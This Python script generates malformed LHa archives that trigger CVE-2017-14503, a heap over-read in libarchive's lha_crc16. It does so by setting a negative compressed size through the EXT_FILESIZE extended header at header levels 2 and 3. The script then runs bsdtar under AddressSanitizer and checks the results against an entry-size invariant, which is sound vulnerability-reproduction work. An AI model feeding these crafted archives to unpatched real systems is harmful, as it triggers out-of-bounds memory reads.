#!/usr/bin/env python3
"""Generate and run LHa archives that probe the entry-size invariant of
libarchive.cve-2017-14503.

The reported failure is a heap-buffer-overflow read in lha_crc16, reached
from lha_read_data_none, when an LHa entry's compressed size (compsize) is
negative.  archive_read_format_lha_read_header sets
    lha->entry_bytes_remaining = lha->compsize;
and lha_read_data_none caps the available byte count against it
    if (bytes_avail > entry_bytes_remaining)
        bytes_avail = (ssize_t)entry_bytes_remaining;
then calls lha_crc16(crc, buff, bytes_avail) whose length parameter is
size_t.  A negative entry_bytes_remaining makes bytes_avail negative, which
becomes a huge size_t and lha_crc16 reads past the 64 KiB read-ahead buffer.

Invariant probed: entry_bytes_remaining (= compsize) must be >= 0 before any
entry content is read, for every header level and every path that sets
compsize.

compsize can be driven negative only through the EXT_FILESIZE (0x42)
extended header, which stores compsize and origsize as signed 64-bit values.
Header level 1 re-checks `compsize < 0` after the extended headers (goto
invalid), so a negative compsize there is rejected on the base build.
Header levels 2 and 3 have no such check, so a negative compsize reaches the
sink -- these are the sibling branches of the same faulty state.  Header
level 0 reads compsize as an unsigned 32-bit field (never negative).

Usage:
  python3 lhaentry_cases.py list
  python3 lhaentry_cases.py run [--dir DIR] [--bsdtar PATH] [--poc PATH]
  python3 lhaentry_cases.py write --dir DIR          # just write the .lha files

`run` builds each archive, runs `<bsdtar> -xOf <file>` with
ASAN_OPTIONS=detect_leaks=0, and prints one line `<case> <RESULT>` plus a
final `summary:` line.  RESULT is ASAN (a sanitizer report), INV (the
LHAENTRY-INVARIANT marker of scripts/lhaentry_invariant.diff), OK or WRONG.
A case with an expected extraction output is WRONG if the recovered stdout
differs; a reject/overflow case is OK whenever it neither crashes nor fires
the marker.  The oracle is the libarchive LHa reader specification: a valid
archive has a non-negative entry size and an lh0 entry's content is stored
verbatim; a negative entry size is an invalid archive that must be rejected
without an out-of-bounds read.
"""
import argparse
import os
import struct
import subprocess
import sys

BODY = b"HELLO\n"          # 6 bytes, the stored content of the valid entries
INT64_MIN = -(1 << 63)
INT64_MAX = (1 << 63) - 1


def crc16(crc, buf):
    """LHa CRC-16 (reflected poly 0xA001, init 0); matches lha_crc16."""
    for b in buf:
        crc ^= b
        for _ in range(8):
            crc = (crc >> 1) ^ 0xA001 if (crc & 1) else (crc >> 1)
    return crc & 0xFFFF


def calcsum(buf):
    """lha_calcsum: 8-bit sum of the bytes (header sum for levels 0 and 1)."""
    return sum(buf) & 0xFF


def ext_block(sizefield_len, etype, data):
    """One extended header block: <size><type><data>, size incl. all three."""
    size = sizefield_len + 1 + len(data)
    if sizefield_len == 2:
        return struct.pack("<H", size) + bytes([etype]) + data
    return struct.pack("<I", size) + bytes([etype]) + data


def header_crc_over(fixed, blocks, sizefield_len, pad=b""):
    """Replicate the header CRC the reader computes (CRC field read as zero)."""
    c = crc16(0, fixed)
    for etype, data in blocks:
        blk = ext_block(sizefield_len, etype, data)
        if etype != 0x00:
            c = crc16(c, blk)
        else:
            prefix = sizefield_len + 1
            c = crc16(c, blk[:prefix])      # size + type
            c = crc16(c, b"\x00\x00")        # CRC value as zero
            c = crc16(c, blk[prefix + 2:])   # data after the 2-byte CRC
    c = crc16(c, b"\x00" * sizefield_len)    # terminating zero size field
    if pad:
        c = crc16(c, pad)
    return c


def filesize_block(sizefield_len, comp, orig):
    data = struct.pack("<qq", comp, orig)    # signed 64-bit comp, orig
    return (0x42, data)


def build_level2(filename, comp, orig, method=b"-lh0-", filecrc=0):
    sf = 2
    blocks = [(0x01, filename.encode()),             # EXT_FILENAME
              filesize_block(sf, comp, orig)]        # EXT_FILESIZE
    blocks.append((0x00, b"\x00\x00"))               # EXT_HEADER_CRC placeholder
    ext = b""
    for etype, data in blocks:
        ext += ext_block(sf, etype, data)
    ext += struct.pack("<H", 0)                       # terminator
    header_size = 24 + len(ext)
    fixed = bytearray(24)
    struct.pack_into("<H", fixed, 0, header_size)
    fixed[2:7] = method
    struct.pack_into("<I", fixed, 7, comp & 0xFFFFFFFF)   # fixed field (overridden)
    struct.pack_into("<I", fixed, 11, orig & 0xFFFFFFFF)
    struct.pack_into("<I", fixed, 15, 0)                  # mtime
    struct.pack_into("<H", fixed, 21, filecrc)            # file CRC
    fixed[19] = 0x20
    fixed[20] = 2
    hc = header_crc_over(bytes(fixed), blocks, sf)
    # write hc into the EXT_HEADER_CRC block data (first 2 bytes)
    blocks[-1] = (0x00, struct.pack("<H", hc))
    ext = b""
    for etype, data in blocks:
        ext += ext_block(sf, etype, data)
    ext += struct.pack("<H", 0)
    return bytes(fixed) + ext


def build_level3(filename, comp, orig, method=b"-lh0-", filecrc=0):
    sf = 4
    blocks = [(0x01, filename.encode()),
              filesize_block(sf, comp, orig)]
    blocks.append((0x00, b"\x00\x00"))
    ext = b""
    for etype, data in blocks:
        ext += ext_block(sf, etype, data)
    ext += struct.pack("<I", 0)
    header_size = 28 + len(ext)
    fixed = bytearray(28)
    struct.pack_into("<H", fixed, 0, 4)                   # field length == 4
    fixed[2:7] = method
    struct.pack_into("<I", fixed, 7, comp & 0xFFFFFFFF)
    struct.pack_into("<I", fixed, 11, orig & 0xFFFFFFFF)
    struct.pack_into("<I", fixed, 15, 0)
    struct.pack_into("<H", fixed, 21, filecrc)
    struct.pack_into("<I", fixed, 24, header_size)
    fixed[19] = 0x20
    fixed[20] = 3
    hc = header_crc_over(bytes(fixed), blocks, sf)
    blocks[-1] = (0x00, struct.pack("<H", hc))
    ext = b""
    for etype, data in blocks:
        ext += ext_block(sf, etype, data)
    ext += struct.pack("<I", 0)
    return bytes(fixed) + ext


def build_level1(filename, comp, orig, method=b"-lh0-", filecrc=0):
    """Level 1: name inline, header SUM.  Level 1 re-checks compsize < 0
    after the extended headers (goto invalid), so a negative compsize is
    rejected on the base build.

    A non-negative compsize is set through the fixed 32-bit field with no
    extended headers; the reader's `compsize -= extdsize - 2` then leaves it
    unchanged (extdsize == 2, the terminator only).  A negative compsize is
    set through EXT_FILESIZE; the same subtraction keeps it negative, and the
    level-1 guard rejects it (so this path never reaches the content read)."""
    sf = 2
    name = filename.encode()
    namelen = len(name)
    use_ext = comp < 0 or orig < 0 or comp > 0xFFFFFFFF
    blocks = [filesize_block(sf, comp, orig)] if use_ext else []
    ext = b""
    for etype, data in blocks:
        ext += ext_block(sf, etype, data)
    ext += struct.pack("<H", 0)                           # terminator
    # Layout: fixed(22) + name + crc(2) + os(1) + ext-chain ; the reader reads
    # name at offset 22, crc at 22+namelen, consumes header_size-2 bytes, then
    # reads the extended-header chain.  padding = header_size-27-namelen must
    # be >= 0, so header_size = 25 + namelen + len(ext-chain).
    pre = bytearray(22)
    pre[2:7] = method
    if use_ext:
        # fixed compsize must admit the extended headers via the `compsize + 2`
        # read-ahead limit; EXT_FILESIZE then overrides lha->compsize, and the
        # reader's `compsize -= extdsize - 2` keeps a negative value negative.
        compfix = len(ext) + len(BODY)
    else:
        compfix = comp
    struct.pack_into("<I", pre, 7, compfix & 0xFFFFFFFF)
    struct.pack_into("<I", pre, 11, (orig & 0xFFFFFFFF) if orig >= 0 else len(BODY))
    struct.pack_into("<I", pre, 15, 0)
    pre[19] = 0x20
    pre[20] = 1
    pre[21] = namelen
    body_hdr = bytes(pre) + name + struct.pack("<H", filecrc) + b"\x00"  # os byte
    header_size = len(body_hdr) + len(ext)
    hdr = bytearray(body_hdr)
    hdr[0] = (header_size - 2) & 0xFF
    # header sum covers bytes [2 .. header_size) of the whole header image
    full = bytes(hdr) + ext
    s = calcsum(full[2:header_size])
    hdr[1] = s
    return bytes(hdr) + ext


def build_level0(filename, comp, orig, method=b"-lh0-", filecrc=0):
    """Level 0: unsigned 32-bit compsize; no EXT_FILESIZE (never negative)."""
    name = filename.encode()
    namelen = len(name)
    header_size = 24 + namelen        # extdsize = hs - 24 - namelen = 0
    fixed = bytearray(22)
    fixed[0] = (header_size - 2) & 0xFF
    fixed[2:7] = method
    struct.pack_into("<I", fixed, 7, comp & 0xFFFFFFFF)
    struct.pack_into("<I", fixed, 11, orig & 0xFFFFFFFF)
    struct.pack_into("<I", fixed, 15, 0)
    fixed[19] = 0x20
    fixed[20] = 0
    fixed[21] = namelen
    img = bytes(fixed) + name + struct.pack("<H", filecrc)
    s = calcsum(img[2:header_size])
    img = bytearray(img)
    img[1] = s
    return bytes(img)


BUILDERS = {0: build_level0, 1: build_level1, 2: build_level2, 3: build_level3}


def make(level, comp, orig=None, body=BODY, verify=None, method=b"-lh0-"):
    if orig is None:
        orig = len(body)
    filecrc = crc16(0, body)
    hdr = BUILDERS[level]("f.txt", comp, orig, method=method, filecrc=filecrc)
    return hdr + body, verify


# ---- the case set -----------------------------------------------------------
# Each case: name -> (level, compsize, origsize-or-None, verify-stdout-or-None)
# verify set means the archive is valid and bsdtar -xOf must output BODY.
def case_table():
    cases = {}
    # sweep: level-2 lh0, compsize via EXT_FILESIZE, body present
    neg = [("min", INT64_MIN), ("negwide", -(1 << 32) - 1), ("neg65537", -65537),
           ("neg65536", -65536), ("neg2", -2), ("neg1", -1)]
    for nm, v in neg:
        cases[f"sweep_{nm}"] = (2, v, None, None)        # negative -> overflow sink
    cases["sweep_zero"] = (2, 0, None, b"")              # empty entry, no content read
    cases["sweep_eq"] = (2, len(BODY), None, BODY)       # compsize == body -> extract
    for nm, v in [("gt1", len(BODY) + 1), ("big", 100),
                  ("b65536", 65536), ("b65537", 65537), ("max", INT64_MAX)]:
        cases[f"sweep_{nm}"] = (2, v, None, BODY)         # compsize >= body -> body out
    # sibling header levels, negative compsize = -1
    cases["lvl2_neg"] = (2, -1, None, None)              # no guard -> overflow
    cases["lvl3_neg"] = (3, -1, None, None)              # no guard -> overflow
    cases["lvl1_neg"] = (1, -1, None, None)              # level-1 guard rejects (no crash)
    # sibling header levels, valid extract
    cases["lvl0_ok"] = (0, len(BODY), None, BODY)
    cases["lvl1_ok"] = (1, len(BODY), None, BODY)
    cases["lvl2_ok"] = (2, len(BODY), None, BODY)
    cases["lvl3_ok"] = (3, len(BODY), None, BODY)
    # origsize residual: valid compsize, negative origsize (different field)
    cases["orig_neg"] = (2, len(BODY), -1, BODY)
    cases["orig_min"] = (2, len(BODY), INT64_MIN, BODY)
    return cases


def token(cls):
    """Result token written to the cases log; the INV marker is spelled in
    full so scripts/check_predictions.py and scripts/render_cases_table.py
    recognise it (they match <NAME>-INVARIANT, not the abbreviation)."""
    return "LHAENTRY-INVARIANT" if cls == "INV" else cls


def classify(out_bytes, text, verify):
    if "AddressSanitizer" in text or "runtime error:" in text:
        return "ASAN"
    if "LHAENTRY-INVARIANT" in text:
        return "INV"
    if verify is not None:
        return "OK" if out_bytes == verify else "WRONG"
    return "OK"


def run(args):
    cases = case_table()
    d = args.dir
    os.makedirs(d, exist_ok=True)
    env = dict(os.environ, ASAN_OPTIONS="detect_leaks=0")
    results = []
    counts = {"OK": 0, "WRONG": 0, "ASAN": 0, "INV": 0}
    # the dataset PoC, if provided, as a reference input on the same path
    items = list(cases.items())
    for name, (level, comp, orig, verify) in items:
        data, _ = make(level, comp, orig, verify=verify)
        path = os.path.join(d, name + ".lha")
        with open(path, "wb") as fh:
            fh.write(data)
        p = subprocess.run([args.bsdtar, "-xOf", path], env=env,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                           timeout=args.timeout)
        text = (p.stdout + p.stderr).decode("latin-1")
        cls = classify(p.stdout, text, verify)
        counts[cls] += 1
        detail = "" if cls in ("OK", "INV", "ASAN") else \
            " got=%r want=%r" % (p.stdout[:40], (verify or b"")[:40])
        results.append(f"{name} {token(cls)}{detail}")
    if args.poc and os.path.exists(args.poc):
        p = subprocess.run([args.bsdtar, "-xOf", args.poc], env=env,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                           timeout=args.timeout)
        text = (p.stdout + p.stderr).decode("latin-1")
        cls = classify(p.stdout, text, None)
        counts[cls] += 1
        results.append(f"poc {token(cls)}")
    for line in results:
        print(line)
    n = len(results)
    print("summary: %d cases; %d OK, %d WRONG, %d ASAN, %d INV" %
          (n, counts["OK"], counts["WRONG"], counts["ASAN"], counts["INV"]))


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("list")
    for cmd in ("run", "write"):
        pr = sub.add_parser(cmd)
        pr.add_argument("--dir", default="/tmp/lhaentry_cases")
        pr.add_argument("--bsdtar", default="/src/libarchive/bsdtar")
        pr.add_argument("--poc", default="/testcase/oob_decoded.lha")
        pr.add_argument("--timeout", type=int, default=60)
    a = ap.parse_args()
    if a.cmd == "list":
        for name, (level, comp, orig, verify) in case_table().items():
            print(f"{name}\tlevel={level}\tcomp={comp}\torig={orig}\tverify={verify is not None}")
        print("poc\t(dataset /testcase/oob_decoded.lha)")
    elif a.cmd == "write":
        os.makedirs(a.dir, exist_ok=True)
        for name, (level, comp, orig, verify) in case_table().items():
            data, _ = make(level, comp, orig, verify=verify)
            with open(os.path.join(a.dir, name + ".lha"), "wb") as fh:
                fh.write(data)
        print(f"wrote {len(case_table())} archives to {a.dir}")
    else:
        run(a)


if __name__ == "__main__":
    main()
